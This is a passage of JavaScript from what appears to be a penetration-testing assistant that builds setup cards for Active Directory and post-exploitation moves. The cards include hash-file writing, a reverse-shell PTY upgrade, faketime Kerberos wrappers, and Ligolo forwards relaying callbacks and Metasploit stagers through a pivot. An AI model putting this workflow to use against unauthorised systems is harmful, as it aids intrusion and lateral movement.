      if (f.kind === 'blocker.ligolo_keepalive_drop' || f.kind === 'blocker.ligolo_no_session') {
        if (ts > latestDropTs || i > latestDropIdx) { latestDropTs = ts; latestDropIdx = i; }
      } else if (f.kind === 'pivot.listener_active' && f.value) {
        var lp = f.value.listen_port != null ? String(f.value.listen_port) : '';
        var tp = f.value.to_port != null ? String(f.value.to_port) : '';
        var vp = f.value.port != null ? String(f.value.port) : '';
        if (vp === pStr || lp === pStr || tp === pStr) {
          if (ts > latestActiveTs || i > latestActiveIdx) { latestActiveTs = ts; latestActiveIdx = i; }
        }
      }
    }
    if (latestActiveIdx < 0) return false;
    if (latestDropIdx > latestActiveIdx && latestDropTs >= latestActiveTs) return false;
    return true;
  }

  function forwardPrepStep(port, variant, cmd, note, key, done) {
    if (done) {
      return '<div class="cmd cmd-prep cmd-prep-ligolo is-prep-done">'
        + '<div class="cmd-head"><span class="cmd-tag">Done</span>'
        + '<span class="cmd-variant">Forward port ' + esc(String(port)) + ' active in Ligolo</span>'
        + '<button class="btn-ghost prep-undo" data-prep="' + esc(key) + '" title="Show this step again">Show</button></div></div>';
    }
    return '<div class="cmd cmd-prep cmd-prep-ligolo" role="note" aria-label="Ligolo proxy console forward command">'
      + '<div class="cmd-head"><span class="cmd-tag">Forward</span>'
      + '<span class="cmd-ligolo-badge">IN LIGOLO PROXY TAB</span>'
      + '<span class="cmd-variant">' + esc(variant) + '</span>'
      + '<button class="btn-copy" data-copy="' + U.attr(cmd) + '" title="Copy command">Copy</button>'
      + '<button class="btn-ghost prep-done" data-prep="' + esc(key) + '" title="Hide this once you have run it">Got It</button></div>'
      + '<div class="cmd-ligolo-warn">NOT a normal bash tab. If Terminal 1 shows <kbd class="cmd-ligolo-prompt">ligolo-ng &raquo;</kbd> instead of <kbd class="cmd-ligolo-prompt">[Agent : ...] &raquo;</kbd>, run <kbd class="cmd-ligolo-prompt">session</kbd> &rarr; <kbd class="cmd-ligolo-prompt">1</kbd> first.</div>'
      + '<div class="cmd-run"><code>' + esc(cmd) + '</code></div>'
      + (note ? '<div class="cmd-note">' + esc(note) + '</div>' : '') + '</div>';
  }

  function prepStep(tag, variant, cmd, note, key, done, locusHint) {
    if (done) {
      var vStr = String(variant || '');
      var doneText = /^creates\s+/i.test(vStr) ? (vStr.replace(/^creates\s+/i, '') + ' written') : vStr;
      return '<div class="cmd cmd-prep is-prep-done">'
        + '<div class="cmd-head"><span class="cmd-tag">Done</span>'
        + '<span class="cmd-variant">' + esc(doneText) + '</span>'
        + '<button class="btn-ghost prep-undo" data-prep="' + esc(key) + '" title="Show this step again">Show</button></div></div>';
    }
    var locMode = locusHint || (/^(?:Write|Add \/etc\/hosts|Clock Skew|Serve|Verify|In-Band \(Kali\))/i.test(String(tag || '')) ? 'kali'
      : (/^(?:Stage Tool|Upgrade PTY|In-Band \(Target\))/i.test(String(tag || '')) ? 'target' : ''));
    var locusBadge = locMode === 'kali'
      ? '<span class="prep-locus-badge prep-locus-kali">RUN ON KALI</span>'
      : (locMode === 'target' ? '<span class="prep-locus-badge prep-locus-target">RUN ON TARGET</span>' : '');
    return '<div class="cmd cmd-prep">'
      + '<div class="cmd-head"><span class="cmd-tag">' + esc(tag) + '</span>'
      + locusBadge
      + '<span class="cmd-variant">' + esc(variant) + '</span>'
      + '<button class="btn-copy" data-copy="' + U.attr(cmd) + '" title="Copy command">Copy</button>'
      + '<button class="btn-ghost prep-done" data-prep="' + esc(key) + '" title="Hide this once you have run it">Got It</button></div>'
      + '<div class="cmd-run"><code>' + esc(cmd) + '</code></div>'
      + (note ? '<div class="cmd-note">' + esc(note) + '</div>' : '') + '</div>';
  }

  function prepBlock(action, facts, dirs, selLocus, selIdx, filled, cardTargetIp) {
    if (!OBOL.loot) return '';
    var steps = '', doneMap = prepDoneMap();
    // {{userlist}} - the move reads it and obol has proven users to write into it.
    var activeCmdUsesUserlist = !!(action && Array.isArray(action.commands) && action.commands.some(function (c, ci) {
      if (!c || String(c.run || '').indexOf('{{userlist}}') < 0) return false;
      var cf = (facts && facts.forAction) ? facts.forAction(action, c) : facts;
      if (OBOL.pack && OBOL.pack.commandIsEligible && !OBOL.pack.commandIsEligible(c, cf, action)) return false;
      if (OBOL.pack && OBOL.pack.commandSettled && OBOL.pack.commandSettled(c, cf)) return false;
      return true;
    }));
    if (activeCmdUsesUserlist && OBOL.loot.actionUsesToken(action, 'userlist')) {
      var users = OBOL.loot.usernames(facts);
      var ulCmd = OBOL.loot.userlistCommand(facts, dirs);
      if (users.length && ulCmd) {
        var ulKey = 'ul:' + prepHash(ulCmd);
        steps += prepStep('Write', 'creates ' + OBOL.loot.userlistPath(dirs),
          ulCmd, 'Run once, the ' + users.length + ' users OBOL proved, written where every command below reads them.', ulKey, !!doneMap[ulKey], 'kali');
      }
    }
    // {{hashfile}} as an INPUT (a crack move) - obol holds the roasted hashes as facts but no file
    // was written (a stdout roast), so give the operator the line that lays them down for cracking.
    var reqs = [].concat(action.requires_all || []);
    var cracksHashes = reqs.some(function (r) { return /^hash\./.test(r); });
    if (cracksHashes && OBOL.loot.actionUsesToken(action, 'hashfile')) {
      var hfCmd = OBOL.loot.hashfileCommand(facts, action, dirs);
      if (hfCmd) {
        var hfKey = 'hf:' + prepHash(hfCmd);
        steps += prepStep('Write', 'creates ' + OBOL.loot.hashfilePath(dirs, action),
          hfCmd, 'Lay the roasted hashes OBOL captured into the file the crack reads.', hfKey, !!doneMap[hfKey], 'kali');
      }
    }
    // /etc/hosts domain resolution prep step: prevents Kerberos "Temporary failure in name resolution"
    var domFacts = (facts && facts.values) ? facts.values('ad.domain_known') : [];
    var domName = (domFacts[0] && (domFacts[0].name || domFacts[0].domain)) || ((dirs || {}).domain) || '';
    var activeEng = (OBOL.store && OBOL.store.active && OBOL.store.active()) || {};
    var tgtIp = cardTargetIp || (dirs && dirs.target) || (activeEng.params && activeEng.params.target) || '';
    var tgtOpenPorts = tgtIp ? _hostOpenPorts(activeEng, tgtIp) : [];
    var tgtIsNonDcMember = (activeEng && Array.isArray(activeEng.targets) && activeEng.targets.length > 1)
      && tgtOpenPorts.length > 0
      && !tgtOpenPorts.some(function (p) { return p === 88 || p === 389 || p === 636 || p === 3268 || p === 3269 || p === 9389; })
      && !(facts && (facts.has('ad.dc_candidate') || facts.has('ad.domain_controller')));
    var needsKerberosHosts = /kerberoast|asrep-roast|bloodhound/i.test(action.id || '')
      || (/win-interactive-shell/i.test(action.id || '') && facts && facts.has('kerberos.tickets'));
    if (domName && tgtIp && !tgtIsNonDcMember && needsKerberosHosts) {
      var dcFqdn = '';
      var fqdnVals = (facts && typeof facts.values === 'function') ? (facts.values('host.fqdn') || []) : [];
      for (var fqi = 0; fqi < fqdnVals.length; fqi++) {
        var fqc = String((fqdnVals[fqi] && (fqdnVals[fqi].fqdn || fqdnVals[fqi].hostname || fqdnVals[fqi].name)) || '').trim();
        if (fqc && fqc.indexOf('.') > 0 && fqc.toLowerCase() !== domName.toLowerCase()) { dcFqdn = fqc; break; }
      }
      if (!dcFqdn && facts && typeof facts.values === 'function') {
        var hnVals = facts.values('host.hostname') || [];
        for (var hni = 0; hni < hnVals.length; hni++) {
          var hnc = String((hnVals[hni] && (hnVals[hni].name || hnVals[hni].hostname)) || '').trim();
          if (!hnc) continue;
          var hncFull = hnc.indexOf('.') > 0 ? hnc : (hnc + '.' + domName);
          if (hncFull.toLowerCase() !== domName.toLowerCase()) { dcFqdn = hncFull; break; }
        }
      }
      if (!dcFqdn && OBOL.command && typeof OBOL.command.buildContext === 'function') {
        var hcCtx = OBOL.command.buildContext(facts, { params: activeEng.params || {}, target: tgtIp });
        if (hcCtx && hcCtx.dc_fqdn && String(hcCtx.dc_fqdn).indexOf('.') > 0 && String(hcCtx.dc_fqdn).toLowerCase() !== domName.toLowerCase()) {
          dcFqdn = String(hcCtx.dc_fqdn).trim();
        }
      }
      var hostEntry = dcFqdn ? (dcFqdn + ' ' + domName) : domName;
      var hostsCmd = 'echo "' + tgtIp + ' ' + hostEntry + '" | sudo tee -a /etc/hosts';
      var hostsKey = 'hosts:' + prepHash(hostsCmd);
      steps += prepStep('Add /etc/hosts', 'maps ' + hostEntry + ' to ' + tgtIp,
        hostsCmd, 'Crucial for Kerberos and LDAP: prevents "Temporary failure in name resolution" errors.', hostsKey, !!doneMap[hostsKey], 'kali');
    }
    var needsPtyPrep = (action.id === 'linux-user-switch' || action.id === 'sudo-abuse')
      && (selLocus === 'onhost' || (!selLocus && action.locus === 'onhost'))
      && facts && typeof facts.has === 'function'
      && facts.has('foothold.linux')
      && !facts.has('ssh.authenticated')
      && !facts.has('shell.pty_ready');
    if (needsPtyPrep) {
      var ptyCmd = "python3 -c 'import pty; pty.spawn(\"/bin/bash\")' || script -qc /bin/bash /dev/null";
      var ptyKey = 'pty:' + (tgtIp || 'host');
      steps += prepStep('Upgrade PTY', 'stabilizes raw shell before interactive su or sudo',
        ptyCmd, 'Non-SSH reverse shells lack a controlling TTY and can hang on interactive su / sudo password prompts until upgraded.', ptyKey, !!doneMap[ptyKey], 'target');
    }
    return steps ? '<div class="move-prep"><span class="mini-label">Set Up First</span>' + steps + '</div>' : '';
  }

  // Per-command setup block: permanently co-located right above the command row that needs it so
  // clicking between commands never injects or deletes card-top banners.
  function cmdPrepBlock(action, activeIdx, activeCmdObj, activeFilledObj, facts, dirs, selLocus, cardTargetIp) {
    if (!OBOL.loot || !activeCmdObj || isGuidedStepperMove(action)) return '';
    var steps = '', doneMap = prepDoneMap();
    var activeEng = (OBOL.store && OBOL.store.active && OBOL.store.active()) || {};
    var tgtIp = cardTargetIp || (dirs && dirs.target) || (activeEng.params && activeEng.params.target) || '';
    var activeFilledText = (activeFilledObj && activeFilledObj.filled) || '';
    if (!activeFilledText && OBOL.command && typeof OBOL.command.fillCommand === 'function') {
      var tmpFill = OBOL.command.fillCommand(activeCmdObj.run || '', facts, fillOptsForTarget(activeEng, activeEng.params || {}, tgtIp, action));
      activeFilledText = (tmpFill && tmpFill.filled) || '';
    }
    var skewExecLoc = (OBOL.pack && typeof OBOL.pack.commandExecutionLocus === 'function') ? OBOL.pack.commandExecutionLocus(activeCmdObj, action) : (selLocus || 'remote');
    var skewVals = [];
    if (skewExecLoc !== 'onhost' && action.id !== 'fix-clock-skew' && facts && typeof facts.values === 'function') {
      skewVals = (facts.values('kerberos.clock_skew') || []).concat(facts.values('host.clock_skew') || [], facts.values('blocker.clock_skew') || []);
    }
    var skewVal = null, skewDcIp = '';
    for (var ski = 0; ski < skewVals.length; ski++) {
      if (skewVals[ski] && (skewVals[ski].faketime_arg || skewVals[ski].label || skewVals[ski].offset_seconds !== undefined || skewVals[ski].error || skewVals[ski].detail)) {
        skewVal = skewVals[ski];
        break;
      }
    }
    var isStandaloneNonAdLinux = !!(facts && typeof facts.has === 'function' && facts.has('os.linux')
      && !facts.has('ad.domain_known') && !facts.has('ad.dc_candidate') && !facts.has('kerberos.reachable') && !facts.has('ldap.reachable') && !facts.has('port:88'));
    if (!skewVal && !isStandaloneNonAdLinux && skewExecLoc !== 'onhost' && action.id !== 'fix-clock-skew' && activeEng && Array.isArray(activeEng.facts)) {
      var curDom = (dirs && dirs.domain ? String(dirs.domain) : '').toLowerCase();
      for (var dci = 0; dci < activeEng.facts.length; dci++) {
        var dcf = activeEng.facts[dci];
        if (!dcf || dcf.state !== 'supported' || (dcf.kind !== 'ad.domain_controller' && dcf.kind !== 'ad.dc_candidate') || !/^host:/.test(dcf.scope || '')) continue;
        var dfDom = String((dcf.value && dcf.value.domain) || '').toLowerCase();
        if (!curDom || !dfDom || dfDom === curDom) { skewDcIp = dcf.scope.slice(5); break; }
      }
      if (skewDcIp) {
        for (var sfi = 0; sfi < activeEng.facts.length; sfi++) {
          var sf0 = activeEng.facts[sfi];
          if (!sf0 || sf0.state !== 'supported' || sf0.scope !== ('host:' + skewDcIp) || !sf0.value) continue;
          if (sf0.kind === 'kerberos.clock_skew' || sf0.kind === 'host.clock_skew' || sf0.kind === 'blocker.clock_skew') {
            skewVal = sf0.value;
            break;
          }
        }
      }
    }
    if (skewVal) {
      var strippedCmdForKrb = String(activeFilledText || '').replace(/'[^']*'/g, ' ').replace(/"[^"]*"/g, ' ');
      var actUsesKrb = /^(?:kerberoast|asrep-roast|ticket-reuse|silver-ticket|golden-ticket|diamond-ticket|kerberos-relay|cert-authenticate|cert-template-abuse|shadow-credentials|delegation-abuse|constrained-delegation|nopac|timeroasting)$/i.test(action.id || '')
        || /(?:^|\s)(?:--kerberos|--use-kcache|--aesKey)\b|KRB5CCNAME=|\bimpacket-(?:GetUserSPNs|GetNPUsers|getTGT|getST)\b|\bkerbrute\b|\bcertipy(?:-ad)?\b/i.test(activeFilledText)
        || /\b(?:impacket-[A-Za-z0-9_]+|bloodyAD|bloodhound-python|certipy(?:-ad)?|evil-winrm|ldapsearch|rpcclient|smbclient|(?:nxc|netexec|crackmapexec|cme)\s+(?:smb|ldap|winrm|mssql|wmi|rdp))\b[^;\r\n]*(?:^|\s)-k\b/i.test(strippedCmdForKrb);
      if (/\bbloodhound-python\b/i.test(activeFilledText) && !/(?:^|\s)(?:-k|--kerberos)\b/i.test(activeFilledText)) actUsesKrb = false;
      if (/^\s*(?:powershell(?:\.exe)?\b|pwsh(?:\.exe)?\b|cmd(?:\.exe)?\s+\/c\b|\.\\|\.[\\\/]|[A-Za-z]:\\|[A-Za-z0-9_.-]+\.exe\b)/i.test(activeFilledText)
          || /\b(?:Rubeus|Whisker|KrbRelayUp|Certify|SharpGPOAbuse|SharpSCCM|SharpWSUS)\.exe\b/i.test(activeFilledText)
          || /\b(?:hashcat|john)\b/i.test(activeFilledText)
          || /^\s*(?:sudo\s+)?(?:rdate|ntpdate|ntpsec-ntpdate|python3?\s+-m\s+http\.server)\b/i.test(activeFilledText)) actUsesKrb = false;
      if (actUsesKrb) {
        var ftOffPrep = String(skewVal.faketime_arg || (typeof skewVal.offset_seconds === 'number' && Math.abs(skewVal.offset_seconds) >= 120 ? ((skewVal.offset_seconds >= 0 ? '+' : '-') + Math.abs(Math.round(skewVal.offset_seconds)) + 's') : '') || skewVal.label || '').trim();
        var skewLblPrep = String(skewVal.label || ftOffPrep || '>5m drift').trim();
        var skewHost = skewDcIp || tgtIp || 'DC';
        var alreadyFtWrapped = /^\s*(?:(?:mkdir\s+-p\s+\S+|export\s+[A-Z0-9_]+=[^\s;]+)\s*&&\s*)*(?:[A-Z0-9_]+=\S+\s+)*faketime\b/i.test(activeFilledText);
        if (alreadyFtWrapped) {
          var verifySkewCmd = 'ntpsec-ntpdate -q ' + skewHost + ' || rdate -n -p ' + skewHost;
          var skewAutoKey = 'skew:' + prepHash(skewLblPrep + ':' + verifySkewCmd);
          steps += prepStep('Clock Skew (' + skewLblPrep + ')', 'auto-wrapped vs ' + skewHost,
            verifySkewCmd,
            'Target clock differs from Kali (> 5m Kerberos tolerance). The command below is automatically wrapped with faketime (leaves your Kali system clock untouched). Optional read-only DC time check above.',
            skewAutoKey, !!doneMap[skewAutoKey]);
        } else {
          var ftPrefixPrep = ftOffPrep
            ? ("faketime -f '" + ftOffPrep.replace(/'/g, "'\\''") + "'")
            : ('faketime "$(DC_T=$(rdate -n -p ' + (skewDcIp || tgtIp || '127.0.0.1') + ' 2>/dev/null || net time -S ' + (skewDcIp || tgtIp || '127.0.0.1') + ' 2>/dev/null); date -d "${DC_T:-now}" \'+%Y-%m-%d %H:%M:%S\')"');
          var skewBody = activeFilledText || 'date';
          var skewWrappedCmd = (!/[;\n]/.test(skewBody) && !/&&/.test(skewBody))
            ? (ftPrefixPrep + ' ' + skewBody)
            : (ftPrefixPrep + ' bash -c ' + _shQuote(skewBody));
          var skewPrepKey = 'skew:' + prepHash(skewWrappedCmd);
          steps += prepStep('Clock Skew (' + skewLblPrep + ')', 'detected vs ' + skewHost,
            skewWrappedCmd,
            'Target clock differs from Kali (> 5m Kerberos tolerance). Run under faketime without mutating your Kali VM clock.',
            skewPrepKey, !!doneMap[skewPrepKey]);
        }
      }
    }
    var cbPortInfo = extractCallbackListenerPort(action, activeCmdObj, activeFilledText, dirs, activeEng, tgtIp, facts);
    if (cbPortInfo) {
      var lsnKey = 'listener:' + (action.id || 'move') + ':' + (tgtIp || 'host') + ':' + cbPortInfo.port;
      var actOs = Array.isArray(action.os) ? action.os : [];
      var isWinCb = actOs.indexOf('windows') >= 0
        || (facts && typeof facts.has === 'function' && (facts.has('os.windows') || facts.has('foothold.windows')));
      steps += listenerPrepStep(cbPortInfo, activeEng, lsnKey, !!doneMap[lsnKey], tgtIp, isWinCb);
    }
    var pivRoute = (tgtIp && OBOL.store && typeof OBOL.store.pivotRouteForTarget === 'function') ? OBOL.store.pivotRouteForTarget(tgtIp) : null;
    var hasActiveLigoloFact = !!(tgtIp && activeEng && Array.isArray(activeEng.facts) && activeEng.facts.some(function (tf) {
      return tf && tf.state === 'supported' && tf.kind === 'pivot.tunnel.active' && tf.value && String(tf.value.type || '').toLowerCase() === 'ligolo' && tf.value.active !== false;
    }));
    var isLigoloRouteActive = !!(pivRoute && pivRoute.active && pivRoute.via === 'ligolo' && pivRoute.tunnelKind !== 'socks'
      && !(pivRoute.pivotHost && OBOL.pack && OBOL.pack.ligoloAwaitingKernelRoute && OBOL.pack.ligoloAwaitingKernelRoute(facts, activeEng, pivRoute.pivotHost)));
    var reachValsForCb = (tgtIp && facts && typeof facts.values === 'function') ? (facts.values('tunnel.reachable_via_pivot') || []) : [];
    var hasActiveLigoloReachCb = reachValsForCb.some(function (v) {
      if (!v || v.active !== true) return false;
      if (v.via !== 'ligolo' || v.tunnelKind === 'socks') return false;
      if (v.pivotHost && OBOL.pack && OBOL.pack.ligoloAwaitingKernelRoute && OBOL.pack.ligoloAwaitingKernelRoute(facts, activeEng, v.pivotHost)) return false;
      var tgt24Cb = /^(\d{1,3}\.\d{1,3}\.\d{1,3})\./.exec(String(tgtIp).trim());
      var piv24Cb = v.pivotHost ? /^(\d{1,3}\.\d{1,3}\.\d{1,3})\./.exec(String(v.pivotHost).trim()) : null;
      if (tgt24Cb && piv24Cb && tgt24Cb[1] === piv24Cb[1]) return false;
      return true;
    });
    var isPackLigoloPivotCb = !!(tgtIp && OBOL.pack && typeof OBOL.pack.isPivotRoutedTarget === 'function'
      && OBOL.pack.isPivotRoutedTarget(facts, activeEng, tgtIp)
      && ((pivRoute && pivRoute.via === 'ligolo' && pivRoute.tunnelKind !== 'socks') || hasActiveLigoloFact || hasActiveLigoloReachCb));
    var isInternalPivotCb = !!(tgtIp && (isLigoloRouteActive || hasActiveLigoloReachCb || isPackLigoloPivotCb));
    var pivCbIpHint = !isInternalPivotCb ? '' : ((dirs && dirs._pivotCallbackIp) || (activeEng && Array.isArray(activeEng.facts) ? (function () {
      var t24 = /^(\d{1,3}\.\d{1,3}\.\d{1,3})\./.exec(String(tgtIp).trim());
      var pHost = pivRoute && pivRoute.pivotHost ? String(pivRoute.pivotHost) : '';
      for (var i = 0; i < activeEng.facts.length; i++) {
        var pf = activeEng.facts[i];
        if (!pf || pf.state === 'refuted' || (pf.kind !== 'scan.local.interfaces' && pf.kind !== 'pivot.candidate') || !pf.value) continue;
        if (pHost && pf.scope && pf.scope !== ('host:' + pHost)) continue;
        var ifs = Array.isArray(pf.value.interfaces) ? pf.value.interfaces : [];
        for (var j = 0; j < ifs.length; j++) {
          var candIp = String((ifs[j] && ifs[j].ip) || ifs[j] || '').trim();
          if (!candIp || candIp === pHost || candIp === tgtIp) continue;
          if (t24 && candIp.indexOf(t24[1] + '.') === 0) return candIp;
        }
      }
      return '';
    })() : ''));
    var forwardedPorts = {};
    if (cbPortInfo && tgtIp && isInternalPivotCb) {
      var fwdCmd = ['listener_add', '--addr', '0.0.0.0:' + cbPortInfo.port, '--to', '127.0.0.1:' + cbPortInfo.port, '--tcp'].join(' ');
      var fwdKey = 'ligfwd:' + tgtIp + ':' + cbPortInfo.port;
      forwardedPorts[String(cbPortInfo.port)] = true;
      var fwdDone = !!doneMap[fwdKey] || hasActiveLigoloListener(activeEng, cbPortInfo.port);
      var fwdNote = pivCbIpHint
        ? ('Relays pivot ' + pivCbIpHint + ':' + cbPortInfo.port + ' back to Kali :' + cbPortInfo.port + '.')
        : ('Relays pivot callbacks on :' + cbPortInfo.port + ' back to Kali :' + cbPortInfo.port + '.');
      steps += forwardPrepStep(cbPortInfo.port, 'forward callback :' + cbPortInfo.port + ' through pivot', fwdCmd, fwdNote, fwdKey, fwdDone);
      var activeFilledRun = String(activeFilledText || (activeCmdObj && activeCmdObj.run) || '');
      var srvPortM = /\bSRVPORT=(\d{2,5})\b/i.exec(activeFilledRun);
      if (srvPortM && srvPortM[1] && !forwardedPorts[srvPortM[1]]) {
        var srvP = srvPortM[1];
        forwardedPorts[srvP] = true;
        var srvFwdCmd = ['listener_add', '--addr', '0.0.0.0:' + srvP, '--to', '127.0.0.1:' + srvP, '--tcp'].join(' ');
        var srvFwdKey = 'ligfwd:' + tgtIp + ':' + srvP;
        var srvFwdDone = !!doneMap[srvFwdKey] || hasActiveLigoloListener(activeEng, srvP);
        steps += forwardPrepStep(srvP, 'forward Metasploit stager :' + srvP + ' through pivot', srvFwdCmd, 'Relays pivot ' + (pivCbIpHint || 'callback') + ':' + srvP + ' HTTP stager back to Kali :' + srvP + '.', srvFwdKey, srvFwdDone);
      }
    }
    var actCmdExecLocus = (activeCmdObj && OBOL.pack)
      ? (OBOL.pack.commandExecutionLocus ? OBOL.pack.commandExecutionLocus(activeCmdObj) : OBOL.pack.commandLocus(activeCmdObj))
      : selLocus;
    if ((selLocus === 'onhost' || actCmdExecLocus === 'onhost') && OBOL.pack && typeof OBOL.pack.requiredStagedTool === 'function') {
      var targetFacts = (tgtIp && OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(tgtIp) : facts;
      var stagedCandidates = [];
      var seenStagedKeys = {};
      function considerCmdForStaging(c) {
        var cExecLoc = c && OBOL.pack ? (OBOL.pack.commandExecutionLocus ? OBOL.pack.commandExecutionLocus(c) : OBOL.pack.commandLocus(c)) : '';
        if (!c || cExecLoc !== 'onhost') return;
        var cf = (targetFacts && targetFacts.forAction) ? targetFacts.forAction(action, c) : targetFacts;
        if (OBOL.pack.commandSettled && OBOL.pack.commandSettled(c, cf)) return;
        if (OBOL.pack.commandIsEligible && !OBOL.pack.commandIsEligible(c, cf, action)) return;
        var stList = (typeof OBOL.pack.requiredStagedTools === 'function')
          ? OBOL.pack.requiredStagedTools(c, cf)
          : (function () { var one = OBOL.pack.requiredStagedTool(c, cf); return one ? [one] : []; })();
        for (var si = 0; si < stList.length; si++) {
          var st = stList[si];
          if (!st || seenStagedKeys[st.key]) continue;
          if (OBOL.pack.isToolStagedOnHost && OBOL.pack.isToolStagedOnHost(st, cf, { factsOnly: true })) continue;
          seenStagedKeys[st.key] = 1;
          stagedCandidates.push(st);
        }
      }
      considerCmdForStaging(activeCmdObj);
      if (stagedCandidates.length > 0) {
        var prof = arsenalProfile();
        var wwwdir = (prof && prof.wwwdir) || '/home/kali/.obol/arsenal/www';
        var lhost = (dirs && dirs.lhost) || (activeEng.params && activeEng.params.lhost) || '<lhost>';
        var anyWinStage = stagedCandidates.some(function (stItem) { return stItem && stItem.os === 'windows'; });
        var fhWinVals = (targetFacts && typeof targetFacts.values === 'function') ? (targetFacts.values('foothold.windows') || []) : [];
        var hasExplicitWinrmFoothold = fhWinVals.some(function (fv) {
          var sh = String((fv && (fv.shell || fv.via || fv.method)) || '').toLowerCase();
          return sh === 'winrm' || sh === 'evil-winrm';
        });
        var hasEvilWinrmSource = Array.isArray(activeEng.facts) && activeEng.facts.some(function (ef) {
          if (!ef || ef.state !== 'supported' || ef.scope !== ('host:' + tgtIp)) return false;
          if (ef.kind !== 'foothold.windows' && ef.kind !== 'access.shell') return false;
          return /^(?:evil-winrm|winrm)$/i.test(String(ef.source || '').trim());
        });
        var hasEvilWinrm = !!(targetFacts && (
          targetFacts.has('winrm.authenticated')
          || hasExplicitWinrmFoothold
          || hasEvilWinrmSource
        ));
        if (!hasEvilWinrm && Array.isArray(activeEng.activities)) {
          hasEvilWinrm = activeEng.activities.some(function (act) {
            if (!act) return false;
            var actTgt = act.target || (/^host:/.test(act.scope || '') ? act.scope.slice(5) : '');
            if (tgtIp && actTgt && actTgt !== tgtIp) return false;
            return /\bevil-winrm\b/i.test(String(act.command || act.dispatch || '')) || /\*Evil-WinRM\*\s+PS\b/i.test(String(act.output || act.stdout || ''));
          });
        }
        var latestTgtAct = null;
        if (Array.isArray(activeEng.activities)) {
          for (var lai = 0; lai < activeEng.activities.length; lai++) {
            var candAct = activeEng.activities[lai];
            if (!candAct) continue;
            var candTgt = candAct.target || (/^host:/.test(candAct.scope || '') ? candAct.scope.slice(5) : '');
            if (tgtIp && candTgt && candTgt !== tgtIp) continue;
            latestTgtAct = candAct;
            break;
          }
        }
        var hasWinrmUploadFail = !!(targetFacts && targetFacts.has('blocker.winrm_upload')) || (latestTgtAct
          ? /WinRM::WinRMHTTPTransportError|WinRM::FS::Core::FileTransporter|Bad HTTP response returned from server|Could not decrypt NTLM message|\bError:\s*upload failed\b|(?:Upload failed|OpenRead)[\s\S]{0,400}?because it is being used by another process/i.test(String(latestTgtAct.output || latestTgtAct.stdout || ''))
          : false);
        var isHttpEnumMethodTab = Boolean(action && (action.id === 'windows-enum' || action.id === 'linux-enum') && activeCmdObj && activeCmdObj.method === 'loadout');
        var isInBandMethodTab = Boolean(activeCmdObj && (activeCmdObj.method === 'inband' || activeCmdObj.method === 'b64'));
        var pinnedTmMode = activeEng && activeEng.ui && activeEng.ui.transferModeByTarget && activeEng.ui.transferModeByTarget[tgtIp || '_global'];
        var canWinrmUpload = Boolean(hasEvilWinrm && !hasWinrmUploadFail && anyWinStage && !(isHttpEnumMethodTab && pinnedTmMode !== 'winrm-upload') && !isInBandMethodTab);
        var effEvilWinrm = Boolean(hasEvilWinrm && !(isHttpEnumMethodTab && pinnedTmMode !== 'winrm-upload') && !isInBandMethodTab);
        var tmInfo = (OBOL.ports && typeof OBOL.ports.resolveTransferMode === 'function')
          ? OBOL.ports.resolveTransferMode(activeEng, targetFacts, tgtIp, {
              hasEvilWinrm: effEvilWinrm,
              hasWinrmUploadFail: hasWinrmUploadFail,
              isWin: anyWinStage,
              forceInBand: isInBandMethodTab ? true : undefined
            })
          : {
              mode: (isInBandMethodTab || (OBOL.ports && OBOL.ports.shouldPreferInBand && OBOL.ports.shouldPreferInBand(activeEng, targetFacts, tgtIp)))
                ? 'inband'
                : (canWinrmUpload ? 'winrm-upload' : 'http'),
              port: '',
              canWinrm: canWinrmUpload
            };
        var stHttp = (OBOL.command && typeof OBOL.command.resolveStagingHttpState === 'function')
          ? OBOL.command.resolveStagingHttpState(activeEng, targetFacts, dirs || activeEng.params || {}, { target: tgtIp })
          : { port: '80', portOwners: {} };
        var stagePort = tmInfo.port || stHttp.port || '80';
        var stBarHtml = "";
        if (OBOL.ports && typeof OBOL.ports.resolveStagingPort === "function") {
          var stMeta = OBOL.ports.resolveStagingPort(activeEng, targetFacts, { target: tgtIp, servesArsenal: true });
          var inBandOn = (tmInfo.mode === "inband");
          var winrmOn = (tmInfo.mode === "winrm-upload");
          var httpOn = (tmInfo.mode === "http");
          var stCands = (stMeta && Array.isArray(stMeta.candidates) && stMeta.candidates.length) ? stMeta.candidates : [{ port: "80" }, { port: "8000" }, { port: "8081" }, { port: "8888" }];
          var stPills = '<span class="prep-port-pills" role="group" aria-label="Switch transfer mode">';
          if (canWinrmUpload) {
            stPills += '<button type="button" class="prep-port-pill' + (winrmOn ? ' is-active' : '') + '" data-select-transfer-mode="winrm" data-target-ip="' + esc(tgtIp) + '" aria-pressed="' + (winrmOn ? 'true' : 'false') + '" title="Upload directly inside Evil-WinRM session">Evil-WinRM</button>';
          }
          for (var sci = 0; sci < stCands.length; sci++) {
            var scp = stCands[sci];
            if (!scp || scp.egressBlocked || scp.blocked) continue;
            var fbSt = stHttp && stHttp.portOwners && stHttp.portOwners[scp.port];
            var scpOwner = (typeof OBOL.ports.describePortOwner === "function")
              ? OBOL.ports.describePortOwner(activeEng, targetFacts, scp.port, { fallbackOwner: fbSt, currentTarget: tgtIp, servesArsenal: true, forRole: "staging" })
              : null;
            var isCurSt = httpOn && String(scp.port) === String(stagePort);
            var isBusySt = Boolean((scp.busy || (scpOwner && scpOwner.occupied && !scpOwner.lingering && !scpOwner.reusableArsenal)) && !isCurSt && !scp.reusing);
            var isLingeringSt = Boolean((scp.lingering || (scpOwner && scpOwner.lingering)) && !isBusySt && !scp.reusing);
            var stPillTag = (scpOwner && scpOwner.pillTag) || scp.pillTag || "busy";
            var showStTag = Boolean((isBusySt || isLingeringSt || (isCurSt && scp.busy)) && !scp.reusing && stPillTag);
            var sCls = "prep-port-pill" + (isCurSt ? " is-active" : "") + (isBusySt ? " is-busy" : "") + (isLingeringSt ? " is-lingering" : "");
            var sTitle = (scpOwner && scpOwner.tooltip) || scp.tooltip || ("Stage over HTTP :" + scp.port);
            var sLbl = ":" + scp.port + (showStTag ? (" (" + stPillTag + ")") : "");
            var lingStStyle = (isLingeringSt && !isCurSt) ? ' style="border-color:rgba(210,153,34,0.55);color:#e3b341"' : '';
            stPills += '<button type="button" class="' + sCls + '" data-select-card-port="staging:' + esc(scp.port) + '" data-target-ip="' + esc(tgtIp) + '" aria-pressed="' + (isCurSt ? 'true' : 'false') + '"' + (isBusySt ? ' disabled' : '') + lingStStyle + ' title="' + U.attr(sTitle) + '">' + esc(sLbl) + '</button>';
          }
